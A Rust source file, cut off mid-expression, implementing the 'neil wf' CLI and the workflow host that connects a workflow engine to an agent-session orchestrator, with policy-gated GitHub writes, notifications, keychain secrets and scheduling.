//! `neil wf …` and the workflow host: the engine's view of the orchestrator, the CAS
//! write path, notifications and the keychain.
use crate::{
    cli::{WfCmd, WfScheduleCmd},
    wire::Wire,
};
use anyhow::{Result, anyhow};
use async_trait::async_trait;
use neil_board::Surface;
use neil_core::{EnvId, PrRef, RepoSlug, SessionId};
use neil_github::{GhAction, GhClient, permits_repo};
use neil_orchestrator::{Orchestrator, SpawnRequest};
use neil_runner::{
    Answer, Body, MenuDigit, Precondition, ProcessExec, Redactor, Secret, Shape, Verify, WriteOp,
    WriteOutcome, body_sha256,
};
use neil_storage::{Db, SessionStatus};
use neil_workflow::{
    ClaudeReq, Engine, GhRead, GhWrite, History, Host, Loaded, Origin, ProcOut, ProcSpec, Registry,
    RunOpts, SessionState, discover,
    engine::now_unix,
    host::parse_pr,
    sched::sched_opts,
    schedule::{self, Spec},
};
use serde_json::{Value, json};
use std::{collections::BTreeMap, path::PathBuf, process::ExitCode, sync::Arc, time::Duration};

/// What an `answer` step's `when` was evaluated on.
struct Asked {
    question: String,
    /// [`neil_orchestrator::AskedPrompt::dialog`] of the screen when the question was handed out; `None` when
    /// the screen did not show that question then (nothing is answered).
    dialog: Option<[u8; 32]>,
}

pub struct WfHost {
    pub orch: Arc<Orchestrator>,
    pub db: Db,
    pub gh: GhClient<ProcessExec>,
    pub history: History,
    pub profile: String,
    /// Drive the orchestrator while waiting (CLI). The GUI drives it already.
    pub drive: bool,
    /// Session → the question last handed to an `answer` step (what its `when` was checked
    /// against) and the dialog on screen then. `answer` takes it and refuses unless the
    /// prompt on screen asks the same in the same dialog (SA-01: a command box differs).
    asked: std::sync::Mutex<std::collections::HashMap<String, Asked>>,
}

impl WfHost {
    pub fn new(w: &Wire, history: History, profile: String, drive: bool) -> Self {
        Parts::of(w).host(history, profile, drive)
    }
    fn asked(&self) -> std::sync::MutexGuard<'_, std::collections::HashMap<String, Asked>> {
        self.asked.lock().unwrap_or_else(|p| p.into_inner())
    }
    fn pr(s: &str) -> Result<PrRef, String> {
        let (repo, number) = parse_pr(s)?;
        Ok(PrRef { repo, number })
    }
    /// Repo policy gate for a write; a repository not in the config is refused.
    fn permitted(&self, pr: &PrRef, a: GhAction) -> Result<(), String> {
        let cfg = self.orch.cfg();
        let repo = cfg
            .repos
            .iter()
            .find(|r| r.slug == pr.repo)
            .ok_or(format!("{} is not a configured repository", pr.repo))?;
        if permits_repo(repo, a) {
            Ok(())
        } else {
            Err(format!("{} policy does not allow {}", pr.repo, a.label()))
        }
    }
}

/// `NEIL_SECRET_<NAME>`, scoped like every other env override to the run's profile
/// (`…__<PROFILE>` outside `default`), so one login's override never reaches another's.
/// `None` for an invalid secret name or profile.
fn secret_env_var(profile: &str, name: &str) -> Option<String> {
    neil_core::config::profile::secret_env_var(profile, name)
}

/// The desktop notifier is the `os` bridge; a profile without it (or unknown) gets none.
fn os_notify_allowed(cfg: &neil_core::config::Config, profile: &str) -> bool {
    neil_core::config::profile(cfg, profile).is_some_and(|p| p.allows_bridge("os"))
}

/// A `claude` step's profile: the step's own literal (shown in review), else the run's.
fn step_profile(step: Option<String>, run: &str) -> String {
    step.unwrap_or_else(|| run.to_string())
}

/// A `run` step's child gets the run's profile as `NEIL_PROFILE` (a step itself cannot set
/// `NEIL_*`), so `neil …` inside it (e.g. `neil anu post --auto`) acts as the profile the
/// run — or the schedule — is under, never the default one.
fn with_run_profile(mut p: ProcSpec, profile: &str) -> ProcSpec {
    let k = neil_core::config::PROFILE_ENV;
    p.env.retain(|(n, _)| n != k);
    p.env
        .push((k.into(), neil_workflow::host::EnvVal::Plain(profile.into())));
    p
}

fn sid(s: &str) -> Result<SessionId, String> {
    s.parse().map_err(|e| format!("session {s:?}: {e}"))
}

#[async_trait]
impl Host for WfHost {
    async fn spawn_claude(&self, r: ClaudeReq) -> Result<String, String> {
        let repo = r
            .repo
            .as_deref()
            .map(str::parse::<RepoSlug>)
            .transpose()
            .map_err(|e| e.to_string())?;
        let env = r
            .env
            .as_deref()
            .map(str::parse::<EnvId>)
            .transpose()
            .map_err(|e| e.to_string())?;
        self.orch
            .spawn(SpawnRequest {
                repo,
                env,
                task: r.prompt,
                title: r.title,
                parent: None,
                // Explicit: the step's (reviewed, literal) profile, else the one this run
                // was started with — never whatever the window has switched to since.
                profile: Some(step_profile(r.profile, &self.profile)),
                // Explicit `where`, else the profile's default_location.
                location: r.location,
                dir: r.dir.map(std::path::PathBuf::from),
                // The step's agent, else the profile's default_agent.
                agent: r.agent,
                extra_root: None,
                allowed_tools: Vec::new(),
                model: None,
                add_dirs: Vec::new(),
                // A workflow step: the limit forecast may hold it.
                unattended: true,
                ..Default::default()
            })
            .await
            .map(|id| id.to_string())
            .map_err(|e| e.to_string())
    }

    async fn run_process(&self, p: ProcSpec) -> Result<ProcOut, String> {
        neil_workflow::proc::run(with_run_profile(p, &self.profile)).await
    }

    async fn session_state(&self, id: &str) -> Result<SessionState, String> {
        let id = sid(id)?;
        let st = self.db.get_session(&id).map_err(|e| e.to_string())?.status;
        let ended = !matches!(
            st,
            SessionStatus::Queued | SessionStatus::Spawning | SessionStatus::Running
        );
        let evs = self.db.events_since(&id, 0).map_err(|e| e.to_string())?;
        let exit_code = if ended {
            evs.iter()
                .rev()
                .find(|e| e.kind == "session.exited")
                .and_then(|e| e.data.get("code").and_then(Value::as_i64))
        } else {
            None
        };
        // The last turn finished and nothing came after it: no prompt or blocking screen,
        // no new turn, nothing typed.
        let turn_done = !ended
            && evs
                .iter()
                .rev()
                .find(|e| {
                    matches!(
                        e.kind.as_str(),
                        "vt.idle"
                            | "vt.working"
                            | "vt.activity"
                            | "vt.decision"
                            | "vt.blocked"
                            | "user.answered"
                            | "user.line"
                    )
                })
                .is_some_and(|e| e.kind == "vt.idle");
        Ok(SessionState {
            ended,
            status: st.as_str().into(),
            exit_code,
            turn_done,
        })
    }

    async fn terminate(&self, id: &str) -> Result<(), String> {
        self.orch
            .terminate(&sid(id)?)
            .await
            .map_err(|e| e.to_string())
    }

    async fn tick(&self) {
        if self.drive {
            self.orch.tick().await;
        }
    }

    async fn pending_question(&self, id: &str) -> Result<Option<String>, String> {
        let evs = self
            .db
            .events_since(&sid(id)?, 0)
            .map_err(|e| e.to_string())?;
        let last = evs.iter().rev().find(|e| {
            matches!(
                e.kind.as_str(),
                "vt.decision" | "vt.decision_cleared" | "user.answered" | "session.exited"
            )
        });
        let q = last
            .filter(|e| e.kind == "vt.decision")
            .and_then(|e| e.data.get("question").and_then(Value::as_str))
            .map(|q| Redactor::default().redact(q.trim()));
        // Remembered for `answer`: it must answer this question in this dialog, not a newer
        // one. The dialog is read now from the live screen, bound only when that screen asks
        // the recorded question (else `answer` refuses: fail closed).
        match &q {
            Some(q) => {
                let dialog = self
                    .orch
                    .issue_guard_with_question(&sid(id)?)
                    .ok()
                    .and_then(|(_, p)| p)
                    .filter(|p| Redactor::default().redact(p.question.trim()) == *q)
                    .map(|p| p.dialog);
                let a = Asked {
                    question: q.clone(),
                    dialog,
                };
                self.asked().insert(id.to_string(), a)
            }
            None => self.asked().remove(id),
        };
        Ok(q)
    }

    async fn answer(&self, id: &str, a: &str) -> Result<(), String> {
        // The question the step evaluated (`when`) — taken, so it is used once.
        let asked = self.asked().remove(id);
        let id = sid(id)?;
        let a = match a {
            "y" => Answer::Yes,
            "n" => Answer::No,
            "enter" => Answer::Enter,
            d => Answer::Option(
                d.parse::<u8>()
                    .ok()
                    .and_then(MenuDigit::new)
                    .ok_or(format!("bad answer {d:?}"))?,
            ),
        };
        // The guard, the question and the dialog come from one read of the screen; the answer
        // goes in only if that is the question and dialog the step decided on (a newer prompt
        // may have replaced it since, and the guard would bind to the newer one).
        let (g, on_screen) = self
            .orch
            .issue_guard_with_question(&id)
            .map_err(|e| e.to_string())?;
        let same = match (asked, on_screen) {
            (Some(a), Some(p)) => {
                a.dialog == Some(p.dialog)
                    && Redactor::default().redact(p.question.trim()) == a.question
            }
            _ => false,
        };
        if !same {
            return Err(
                "the prompt on screen is not the one the step checked; not answered".into(),
            );
        }
        self.orch
            .answer(g, a, Surface::Local)
            .await
            .map_err(|e| e.to_string())
    }

    async fn gh_read(&self, _what: GhRead, pr: &str) -> Result<Value, String> {
        let s = self
            .gh
            .snapshot(&Self::pr(pr)?)
            .await
            .map_err(|e| e.to_string())?;
        serde_json::to_value(s).map_err(|e| e.to_string())
    }

    async fn gh_write(&self, w: GhWrite) -> Result<String, String> {
        let op = match &w {
            GhWrite::Comment { pr, body } => {
                let p = Self::pr(pr)?;
                self.permitted(&p, GhAction::Comment)?;
                let me = neil_github::pr_watch::login(self.gh.runner())
                    .await
                    .ok_or("GitHub login unknown (gh auth status)")?;
                let body = Body::new(body).map_err(|e| e.to_string())?;
                WriteOp {
                    name: "wf:comment".into(),
                    shape: Shape::GhPrComment {
                        repo: p.repo.clone(),
                        number: p.number,
                        body: body.clone(),
                    },
                    verify: Verify::GhPrLastCommentMatches {
                        sha256: body_sha256(body.as_str()),
                    },
                    expect: Precondition::NoCommentByMe {
                        login: me,
                        sha256: body_sha256(body.as_str()),
                    },
                }
            }
            GhWrite::Approve { pr } => {
                let p = Self::pr(pr)?;
                self.permitted(&p, GhAction::Approve)?;
                // Pinned to the head read now; the writer reads head + readiness again.
                let snap = self.gh.snapshot(&p).await.map_err(|e| e.to_string())?;
                let me = neil_github::pr_watch::login(self.gh.runner())
                    .await
                    .ok_or("GitHub login unknown (gh auth status)")?;
                let t = neil_github::pr_watch::ApproveTarget {
                    pr: p,
                    head: snap.head_sha,
                    title: String::new(),
                };
                let cfg = self.orch.cfg();
                return match neil_github::pr_watch::approve(
                    self.gh.runner(),
                    &self.history,
                    &cfg.repos,
                    &t,
                    &me,
                )
                .await
                {
                    neil_github::pr_watch::ApproveResult::Approved => Ok("verified".into()),
                    neil_github::pr_watch::ApproveResult::Skipped(w) => {
                        Err(format!("approve skipped: {w}"))
                    }
                    neil_github::pr_watch::ApproveResult::NeedsHuman(w) => {
                        Err(format!("needs a human: {w}"))
                    }
                };
            }
            GhWrite::AutoMerge { pr } => {
                let p = Self::pr(pr)?;
                self.permitted(&p, GhAction::EnableAutoMerge)?;
                // Bound to the head commit read now; no valid head ⇒ no write. The op
                // carries the approved-and-green gate (SA-10).
                let snap = self.gh.snapshot(&p).await.map_err(|e| e.to_string())?;
                let cfg = self.orch.cfg();
                let repo = cfg
                    .repos
                    .iter()
                    .find(|r| r.slug == p.repo)
                    .ok_or(format!("{} is not a configured repository", p.repo))?;
                neil_github::auto_merge_op(repo, &p, &snap.head_sha, "wf:auto_merge")?
            }
        };
        match self.gh.runner().write(op, &self.history).await {
            WriteOutcome::Verified => Ok("verified".into()),
            WriteOutcome::Failed { reason } => Err(format!("write failed: {reason}")),
            WriteOutcome::NeedsHuman { reason } => Err(format!("needs a human: {reason}")),
        }
    }

    async fn notify(&self, title: &str, text: &str) -> Result<(), String> {
        // Like session notifications: only over the run profile's `notify` bridges.
        if !os_notify_allowed(&self.orch.cfg(), &self.profile) {
            return Ok(());
        }
        let r = neil_bridge::NotifyRequest::new(neil_bridge::NotifyKind::WorkflowDone, title, text);
        // The OS call can block (D-Bus round trip, notify-send): keep it off the async
        // worker, like `OsNotifyBridge`.
        tokio::task::spawn_blocking(neil_core::task::blocking(move || {
            neil_bridge::send_notification(&r)
        }))
        .await
        .map_err(|e| e.to_string())?
        .map(|_| ())
        .map_err(|e| e.to_string())
    }

    fn secret(&self, name: &str) -> Result<Secret, String> {
        let env = secret_env_var(&self.profile, name)
            .ok_or_else(|| format!("invalid secret name {name:?}"))?;
        if let Ok(v) = std::env::var(&env) {
            let v = zeroize::Zeroizing::new(format!("{v}\n"));
            return Secret::from_reader_line(&mut v.as_bytes()).map_err(|e| e.to_string());
        }
        keychain(&neil_core::config::profile::secret_account(
            &self.profile,
            name,
        ))
    }

    fn poll(&self) -> Duration {
        Duration::from_millis(500)
    }
}

#[cfg(feature = "keychain")]
fn keychain(account: &str) -> Result<Secret, String> {
    Secret::from_keychain("neil", account).map_err(|e| format!("keychain entry {account:?}: {e}"))
}
#[cfg(not(feature = "keychain"))]
fn keychain(account: &str) -> Result<Secret, String> {
    Err(format!(
        "secret {account:?}: set NEIL_SECRET_<NAME> or rebuild with --features keychain"
    ))
}

/// What a host is built from, so scheduled runs can get one host per profile.
#[derive(Clone)]
struct Parts {
    orch: Arc<Orchestrator>,
    db: Db,
    runner: Arc<neil_runner::Runner<ProcessExec>>,
}

impl Parts {
    fn of(w: &Wire) -> Self {
        Self {
            orch: w.orchestrator.clone(),
            db: w.db.clone(),
            runner: w.runner.clone(),
        }
    }
    fn host(&self, history: History, profile: String, drive: bool) -> WfHost {
        WfHost {
            orch: self.orch.clone(),
            db: self.db.clone(),
            gh: GhClient::new(self.runner.clone()),
            history,
            profile,
            drive,
            asked: Default::default(),
        }
    }
}

/// Engines for scheduled runs, one per profile: the host (session profile, notify
/// bridges, secrets) is exactly the schedule's profile. An unknown profile is refused.
type SharedEngineFor = Arc<dyn Fn(&str) -> Result<Arc<Engine>, String> + Send + Sync>;

fn engines(w: &Wire, history: History, kinds: Registry, drive: bool) -> SharedEngineFor {
    let parts = Parts::of(w);
    let cache: std::sync::Mutex<std::collections::HashMap<String, Arc<Engine>>> =
        Default::default();
    Arc::new(move |p: &str| {
        if neil_core::config::profile(&parts.orch.cfg(), p).is_none() {
            return Err("not a configured profile".into());
        }
        let mut c = cache.lock().unwrap_or_else(|x| x.into_inner());
        Ok(c.entry(p.to_string())
            .or_insert_with(|| {
                let host = Arc::new(parts.host(history.clone(), p.to_string(), drive));
                Arc::new(Engine::new(kinds.clone(), host, Some(history.clone())))
            })
            .clone())
    })
}

/// A schedule whose profile is not configured makes the workflow invalid (fail closed at
/// load, with the reason in `neil wf show` / `schedule ls`).
pub(crate) fn check_profiles(ls: &mut [Loaded], cfg: &neil_core::config::Config) {
    for l in ls {
        if let Some(p) = l.wf.schedule.as_ref().and_then(|s| s.profile.as_deref())
            && neil_core::config::profile::valid_profile_name(p)
            && neil_core::config::profile(cfg, p).is_none()
        {
            l.errors.push(format!(
                "schedule profile {p:?} is not configured (see [profiles.*] in neil.toml)"
            ));
        }
    }
}

/// User dirs only (config dir, then `~/.neil`; the first wins on a name clash). A
/// repository's `.neil/workflows` is never loaded (see [`repo_warning`]).
pub fn dirs() -> Vec<(PathBuf, Origin)> {
    neil_workflow::user_dirs()
        .into_iter()
        .map(|u| (u, Origin::User))
        .collect()
}

/// Warning naming the workflow files of the working directory's repository that are not
/// loaded, and where to copy them.
pub fn repo_warning() -> Option<String> {
    let files = neil_workflow::ignored_repo_files(&std::env::current_dir().ok()?);
    neil_workflow::repo_files_warning(
        &files,
        neil_workflow::user_dirs().first().map(|p| p.as_path()),
    )
}

/// What `neil wf trust` says: repository workflows are no longer loaded.
pub const TRUST_GONE: &str = "repository workflows (.neil/workflows) are no longer loaded, so there is nothing to trust; copy the file into your own workflows dir (neil wf list shows it) to use it";

/// Built-in step kinds only (`neil wf …`: no plugin host runs in the CLI).
pub fn load(
    h: &History,
    cfg: &neil_core::config::Config,
) -> (Vec<Loaded>, Vec<neil_workflow::LoadError>) {
    load_with(h, &Registry::builtin(), cfg)
}

pub fn load_with(
    h: &History,
    reg: &Registry,
    cfg: &neil_core::config::Config,
) -> (Vec<Loaded>, Vec<neil_workflow::LoadError>) {
    let (mut ls, errs) = discover(&dirs(), reg, &|p| h.pinned(p));
    check_profiles(&mut ls, cfg);
    (ls, errs)
}

/// Workflows the palette offers: runnable and without required inputs.
pub fn palette_names(h: &History, reg: &Registry, cfg: &neil_core::config::Config) -> Vec<String> {
    load_with(h, reg, cfg)
        .0
        .into_iter()
        .filter(|l| l.runnable() && !l.wf.needs_inputs())
        .map(|l| l.wf.name)
        .collect()
}

/// The compiled schedule of a runnable workflow; the same guards as a manual run.
fn scheduled(l: &Loaded) -> Result<Spec, String> {
    if !l.errors.is_empty() {
        return Err(format!("invalid: {}", l.errors.join("; ")));
    }
    if !l.trusted {
        return Err("untrusted repository workflow (neil wf trust)".into());
    }
    let def = l.wf.schedule.as_ref().ok_or("has no [schedule]")?;
    Spec::compile(def).map_err(|e| e.join("; "))
}

pub(crate) fn next_label(spec: &Spec, st: &schedule::State, name: &str, now: i64) -> String {
    if !st.enabled(spec) {
        return "off".into();
    }
    match st.next_fire(spec, name, now) {
        Some(t) => format!("next {}", spec.display(t)),
        None => "ended (outside its start / end window)".into(),
    }
}

fn find<'a>(ls: &'a [Loaded], name: &str) -> Result<&'a Loaded> {
    ls.iter()
        .find(|l| l.wf.name == name)
        .ok_or_else(|| anyhow!("no workflow {name:?} (see `neil wf list`)"))
}

fn parse_inputs(kv: &[String]) -> Result<BTreeMap<String, String>> {
    kv.iter()
        .map(|s| {
            s.split_once('=')
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .ok_or_else(|| anyhow!("--input wants name=value, got {s:?}"))
        })
        .collect()
}

fn ts(t: i64) -> String {
    time::OffsetDateTime::from_unix_timestamp(t)
        .map(|d| {
            format!(
                "{:04}-{:02}-{:02} {:02}:{:02}:{:02}Z",
                d.year(),
                u8::from(d.month()),
                d.day(),
                d.hour(),
                d.minute(),
                d.second()
            )
        })
        .unwrap_or_default()
}

fn trust_state(l: &Loaded) -> &'static str {
    match (l.origin, l.trusted, l.errors.is_empty()) {
        (_, _, false) => "invalid",
        (Origin::User, _, _) => "user",
        (Origin::Repo, true, _) => "repo, trusted",
        (Origin::Repo, false, _) => "repo, UNTRUSTED",
    }
}

pub fn history_for(w: &Wire) -> Result<History> {
    History::new(w.db.clone()).map_err(|e| anyhow!(e))
}

pub async fn cmd(c: WfCmd, w: Wire, profile: String) -> Result<ExitCode> {
    if let Some(m) = repo_warning() {
        eprintln!("warning: {m}");
    }
    let h = history_for(&w)?;
    let (ls, errs) = load(&h, &w.cfg);
    for l in &ls {
        for m in neil_workflow::warnings(&l.wf) {
            eprintln!("warning: {m}");
        }
    }
    match c {
        WfCmd::List { json } => {
            if json {
                let v: Vec<Value> = ls
                    .iter()
                    .map(|l| {
                        json!({"name": l.wf.name, "description": l.wf.description,
                        "path": l.path, "origin": format!("{:?}", l.origin).to_lowercase(),
                        "trusted": l.trusted, "errors": l.errors})
                    })
                    .collect();
                println!("{}", serde_json::to_string_pretty(&v)?);
            } else {
                for l in &ls {
                    println!(
                        "{:<24} {:<18} {}",
                        l.wf.name,
                        trust_state(l),
                        l.wf.description
                    );
                }
                for e in &errs {
                    println!(
                        "{:<24} {:<18} {}",
                        "(unreadable)",
                        e.path.display(),
                        e.error
                    );
                }
                if ls.is_empty() && errs.is_empty() {
                    println!(
                        "no workflows; put TOML files in ~/.neil/workflows (examples: examples/workflows)"
                    );
                }
            }
            Ok(ExitCode::SUCCESS)
        }
        WfCmd::Show { name } => {
            let l = find(&ls, &name)?;
            println!("{} — {}", l.wf.name, l.wf.description);
            println!("file:    {} ({})", l.path.display(), trust_state(l));
            println!("sha256:  {}", l.sha256);
            for (k, i) in &l.wf.inputs {
                println!(
                    "input    {k}{}{} {}",
                    if i.required { " (required)" } else { "" },
                    i.default
                        .as_ref()
                        .map(|d| format!(" = {d:?}"))
                        .unwrap_or_default(),
                    i.description
                );
            }
            for t in &l.wf.triggers {
                println!("trigger  {t:?}");
            }
            for s in &l.wf.steps {
                println!("step     {} ({})", s.id, s.kind);
            }
            for e in &l.errors {
                println!("error    {e}");
            }
            Ok(if l.errors.is_empty() {
                ExitCode::SUCCESS
            } else {
                ExitCode::from(2)
            })
        }
        WfCmd::Run {
            name,
            input,
            dry_run,
            confirm_approve,
        } => {
            let l = find(&ls, &name)?.clone();
            let host = Arc::new(WfHost::new(&w, h.clone(), profile, true));
            let eng = Engine::new(Registry::builtin(), host, Some(h));
            let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
            let opts = RunOpts {
                inputs: parse_inputs(&input)?,
                trigger: "manual".into(),
                dry_run,
                confirm_approve,
                sink: Some(tx),
                ..Default::default()
            };
            let printer = tokio::spawn(neil_core::task::boxed(async move {
                while let Some(l) = rx.recv().await {
                    match l.step {
                        Some(s) => println!("[{s}] {}", l.line),
                        None => println!("{}", l.line),
                    }
                }
            }));
            let r = eng.run(&l, opts).await;
            drop(eng);
            let _ = printer.await;
            let r = r.map_err(|e| anyhow!(e))?;
            println!("run {} {}", r.run_id, r.status);
            Ok(match r.status.as_str() {
                "ok" | "dry-run" => ExitCode::SUCCESS,
                _ => ExitCode::from(1),
            })
        }
        WfCmd::History { name, limit } => {
            for r in h.runs(name.as_deref(), limit).map_err(|e| anyhow!(e))? {
                println!(
                    "{}  {}  {:<20} {:<12} {:<12}{}",
                    r.id,
                    ts(r.started),
                    r.workflow,
                    r.status,
                    r.trigger,
                    r.error.map(|e| format!(" {e}")).unwrap_or_default()
                );
            }
            Ok(ExitCode::SUCCESS)
        }
        WfCmd::Log { run, follow } => {
            let mut seq = 0;
            loop {
                for l in h.logs(&run, seq).map_err(|e| anyhow!(e))? {
                    seq = l.seq;
                    let step = l.step.map(|s| format!("[{s}] ")).unwrap_or_default();
                    println!("{} {step}{}", ts(l.ts), l.line);
                }
                let done = h
                    .run(&run)
                    .map_err(|e| anyhow!(e))?
                    .ok_or_else(|| anyhow!("no run {run:?}"))?
                    .status
                    != "running";
                if !follow || done {
                    break;
                }
                tokio::select! {
                    _ = tokio::signal::ctrl_c() => break,
                    _ = tokio::time::sleep(Duration::from_millis(500)) => {}
                }
            }
            Ok(ExitCode::SUCCESS)
        }
        WfCmd::Trust { path: _ } => {
            eprintln!("neil: {TRUST_GONE}");
            if let Some(d) = neil_workflow::user_dirs().first() {
                eprintln!("neil: copy to {}", d.display());
            }
            Ok(ExitCode::FAILURE)
        }
        WfCmd::Untrust { path } => {
            let key = neil_workflow::discover::trust_key(&path);
            let gone = h.unpin(&key).map_err(|e| anyhow!(e))?;
            println!("{}", if gone { "untrusted" } else { "was not trusted" });
            Ok(ExitCode::SUCCESS)
        }
        WfCmd::Schedule(s) => schedule_cmd(s, &h, &ls),
        WfCmd::Serve => {
            let host = Arc::new(WfHost::new(&w, h.clone(), profile, true));
            let eng = Arc::new(Engine::new(Registry::builtin(), host, Some(h.clone())));
            let ef = engines(&w, h.clone(), Registry::builtin(), true);
            let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<neil_workflow::LogLine>();
            tokio::spawn(neil_core::task::boxed(async move {
                while let Some(l) = rx.recv().await {
                    let step = l.step.map(|s| format!("[{s}] ")).unwrap_or_default();
                    println!("{} {} {step}{}", ts(l.ts), l.workflow, l.line);
                }
            }));
            let (hl, cfg) = (h.clone(), w.cfg.clone());
            let sched = neil_workflow::Scheduler {
                engine: eng,
                engine_for: Box::new(move |p| ef(p)),
                history: h,
                load: Box::new(move || load(&hl, &cfg).0),
                sink: Some(tx),
                every: Duration::from_secs(5),
            };
            println!("serving schedules and event triggers; Ctrl-C to stop");
            sched
                .serve(async {
                    let _ = tokio::signal::ctrl_c().await;
                })
                .await;
            Ok(ExitCode::SUCCESS)
        }
    }
}

fn schedule_cmd(c: WfScheduleCmd, h: &History, ls: &[Loaded]) -> Result<ExitCode> {
    let now = now_unix();
    let one = |name: &str| -> Result<(Spec, schedule::State)> {
        let l = find(ls, name)?;
        let spec = scheduled(l).map_err(|e| anyhow!("{name}: {e}"))?;
        Ok((spec, h.sched_state(name).map_err(|e| anyhow!(e))?))
    };
    match c {
        WfScheduleCmd::Ls { json } => {
            let mut rows = vec![];
            for l in ls.iter().filter(|l| l.wf.schedule.is_some()) {
                let name = &l.wf.name;
                let def = l.wf.schedule.as_ref().expect("filtered");
                let st = h.sched_state(name).map_err(|e| anyhow!(e))?;
                let (state, next, spec) = match scheduled(l) {
                    Err(e) => ("invalid".to_string(), e, None),
                    Ok(spec) => {
                        let on = if st.enabled(&spec) { "on" } else { "off" };
                        (on.into(), next_label(&spec, &st, name, now), Some(spec))
                    }
                };
                rows.push(json!({
                    "name": name, "state": state, "next": next,
                    "next_unix": spec.as_ref().and_then(|s| st.next_fire(s, name, now)),
                    "profile": def.profile, "cron": def.cron, "every": def.every,
                    "timezone": def.timezone, "missed": format!("{:?}", def.missed).to_lowercase(),
                    "overlap": format!("{:?}", def.overlap).to_lowercase(),
                    "last_run": st.last_run, "queued": st.queued.is_some(),
                }));
            }
            if json {
                println!("{}", serde_json::to_string_pretty(&rows)?);
            } else if rows.is_empty() {
                println!(
                    "no scheduled workflows (add [schedule] to a workflow; see docs/WORKFLOWS.md)"
                );
            } else {
                for r in &rows {
                    let s = |k: &str| r[k].as_str().unwrap_or("-").to_string();
                    println!(
                        "{:<24} {:<8} {:<12} {}{}",
                        s("name"),
                        s("state"),
                        s("profile"),
                        s("next"),
                        r["last_run"]
                            .as_i64()
                            .map(|t| format!("  (last {})", ts(t)))
                            .unwrap_or_default()
                    );
                }
            }
            Ok(ExitCode::SUCCESS)
        }
        WfScheduleCmd::Enable { name } => toggle(h, ls, &name, Some(true), now),
        WfScheduleCmd::Disable { name } => toggle(h, ls, &name, Some(false), now),
        WfScheduleCmd::Reset { name } => toggle(h, ls, &name, None, now),
        WfScheduleCmd::Next { name, count } => {
            let (spec, st) = one(&name)?;
            if !st.enabled(&spec) {
                println!("{name}: schedule is off (`neil wf schedule enable {name}`)");
            }
            let first = st.next_fire(&spec, &name, now);
            let ups = spec.upcoming(&name, now, count);
            if ups.is_empty() {
                println!("{name}: no further runs (outside its start / end window)");
            }
            for (i, t) in ups.iter().enumerate() {
                // The stored next run wins for the first line (it may differ after an edit).
                let t = if i == 0 { first.unwrap_or(*t) } else { *t };
                println!("{}  ({})", spec.display(t), ts(t));
            }
            Ok(ExitCode::SUCCESS)
        }
    }
}

fn toggle(h: &History, ls: &[Loaded], name: &str, on: Option<bool>, now: i64) -> Result<ExitCode> {
    let l = find(ls, name)?;
    let spec = scheduled(l).map_err(|e| anyhow!("{name}: {e}"))?;
    h.set_sched_enabled(name, on).map_err(|e| anyhow!(e))?;
    let st = h.sched_state(name).map_err(|e| anyhow!(e))?;
    println!("{name}: {}", next_label(&spec, &st, name, now));
    Ok(ExitCode::SUCCESS)
}

/// Workflows inside the app: palette runs, the live log buffer and the trigger scheduler.
pub struct Live {
    engine: Arc<Engine>,
    /// Built-ins plus the running plugins' `workflow-steps` kinds.
    kinds: Registry,
    history: History,
    cfg: Arc<neil_core::config::Config>,
    /// Scheduled runs and "run now": the schedule's own profile.
    engine_for: SharedEngineFor,
    log: Arc<std::sync::Mutex<std::collections::VecDeque<String>>>,
    tx: tokio::sync::mpsc::UnboundedSender<neil_workflow::LogLine>,
    rt: tokio::runtime::Handle,
}

const LOG_LINES: usize = 500;

impl Live {
    /// Must be called inside the runtime. The app's orchestrator loop drives sessions.
    /// `kinds`: the step kinds workflows may use (built-ins plus plugin steps).
    pub fn new(w: &Wire, profile: String, kinds: Registry) -> Result<Arc<Self>> {
        let history = history_for(w)?;
        let host = Arc::new(WfHost::new(w, history.clone(), profile, false));
        let engine = Arc::new(Engine::new(kinds.clone(), host, Some(history.clone())));
        let engine_for = engines(w, history.clone(), kinds.clone(), false);
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel::<neil_workflow::LogLine>();
        let log = Arc::new(std::sync::Mutex::new(std::collections::VecDeque::new()));
        let buf = log.clone();
        tokio::spawn(neil_core::task::boxed(async move {
            while let Some(l) = rx.recv().await {
                let step = l.step.map(|s| format!(" [{s}]")).unwrap_or_default();
                let line = format!("{} {}{step} {}", &ts(l.ts)[11..16], l.workflow, l.line);
                let mut b = buf.lock().unwrap_or_else(|p| p.into_inner());
                b.push_back(line);
                neil_core::activity::data_changed();
                while b.len() > LOG_LINES {
                    b.pop_front();
                }
            }
        }));
        Ok(Arc::new(Self {
            engine,
            kinds,
            history,
            cfg: w.cfg.clone(),
            engine_for,
            log,
            tx,
            rt: tokio::runtime::Handle::current(),
        }))
    }

    pub fn names(&self) -> Vec<String> {
        palette_names(&self.history, &self.kinds, &self.cfg)
    }

    /// Runnable scheduled workflows with their next run (palette).
    pub fn schedules(&self) -> Vec<neil_ui::ScheduleLine> {
        let now = now_unix();
        load_with(&self.history, &self.kinds, &self.cfg)
            .0
            .iter()
            .filter(|l| l.runnable())
            .filter_map(|l| {
                let spec = Spec::compile(l.wf.schedule.as_ref()?).ok()?;
                let st = self.history.sched_state(&l.wf.name).ok()?;
                Some(neil_ui::ScheduleLine {
                    name: l.wf.name.clone(),
                    enabled: st.enabled(&spec),
                    next: next_label(&spec, &st, &l.wf.name, now),
                })
            })
            .collect()
    }

    /// Palette: run now under the schedule's profile, or toggle the schedule.
    pub fn schedule(&self, name: &str, op: neil_ui::ScheduleOp) -> Result<String, String> {
        let (ls, _) = load_with(&self.history, &self.kinds, &self.cfg);
        let l = ls
            .into_iter()
            .find(|l| l.wf.name == name)
            .ok_or(format!("no workflow {name:?}"))?;
        let spec = scheduled(&l)?;
        match op {
            neil_ui::ScheduleOp::Enable | neil_ui::ScheduleOp::Disable => {
                let on = op == neil_ui::ScheduleOp::Enable;
                self.history.set_sched_enabled(name, Some(on))?;
                Ok(format!("Schedule {name} {}", if on { "on" } else { "off" }))
            }
            neil_ui::ScheduleOp::RunNow => {
                let eng = (self.engine_for)(&spec.profile)
                    .map_err(|e| format!("profile {:?}: {e}", spec.profile))?;
                let mut o = sched_opts(&spec, "schedule:now", None);
                o.sink = Some(self.tx.clone());
                let tx = self.tx.clone();
                self.rt.spawn(neil_core::task::boxed(async move {
                    if let Err(e) = eng.run(&l, o).await {
                        let _ = tx.send(neil_workflow::LogLine {
                            run_id: String::new(),
                            workflow: l.wf.name.clone(),
                            step: None,
                            line: format!("not started: {e}"),
                            ts: now_unix(),
                        });
                    }
                }));
                Ok(format!(
